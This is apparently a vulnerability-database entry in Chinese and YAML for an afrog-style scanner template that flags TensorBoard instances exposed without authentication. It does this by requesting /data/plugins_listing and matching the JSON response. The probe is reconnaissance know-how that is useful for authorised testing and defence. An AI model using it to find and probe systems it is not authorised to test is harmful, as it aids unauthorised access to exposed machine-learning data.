---
title: 'tensorboard-unauth: Tensorboard Unauth'
cve: ''
severity: 高危
type: ''
vendor: ''
product: tensorboard-unauth
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/tensorboard-unauth.yaml
biupoc_url: https://poc.biu.life/ti/eMOop8PYWWs-dfqXMJQ5DK3iyY_Q-fvRebV_-dEakbWblPGOVC7qawvVnew0btkSMdU
references:
- https://github.com/chaitin/xray/blob/master/pocs/tensorboard-unauth.yml
- https://github.com/SleepingBag945/dddd/releases
- https://cve.imfht.com/poc_detail/cdac9d8596583669044de6fbb071dce6b64ef54f
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/tensorflow/tensorboard/issues/6734
- https://github.com/tensorflow/tensorboard/issues/267
---

# tensorboard-unauth: Tensorboard Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eMOop8PYWWs-dfqXMJQ5DK3iyY_Q-fvRebV_-dEakbWblPGOVC7qawvVnew0btkSMdU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tensorboard-unauth
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tensorboard Unauthenticated

## PoC

```yaml
id: tensorboard-unauth

info:
  name: Tensorboard Unauth
  author: p0wd3r
  severity: high
  verified: true
  reference:
    - https://github.com/tensorflow/tensorboard
  description: |-
    Tensorboard Unauthenticated
  tags: tensorboard,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /data/plugins_listing
      follow_redirects: true
    expression: response.status == 200 && response.content_type.contains("application/json") && response.body.bcontains(b"profile") && response.body.bcontains(b"distributions")
expression: r0()
```

独立文件：[`pocs/2025/2025_tensorboard-unauth-tensorboard-unauth.yaml`](../../pocs/2025/2025_tensorboard-unauth-tensorboard-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/tensorboard-unauth.yaml
- https://github.com/chaitin/xray/blob/master/pocs/tensorboard-unauth.yml
- https://github.com/SleepingBag945/dddd/releases
- https://cve.imfht.com/poc_detail/cdac9d8596583669044de6fbb071dce6b64ef54f
- https://www.ddosi.org/afrog/
- https://cn-sec.com/archives/1325701.html
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/tensorflow/tensorboard/issues/6734
- https://github.com/tensorflow/tensorboard/issues/267
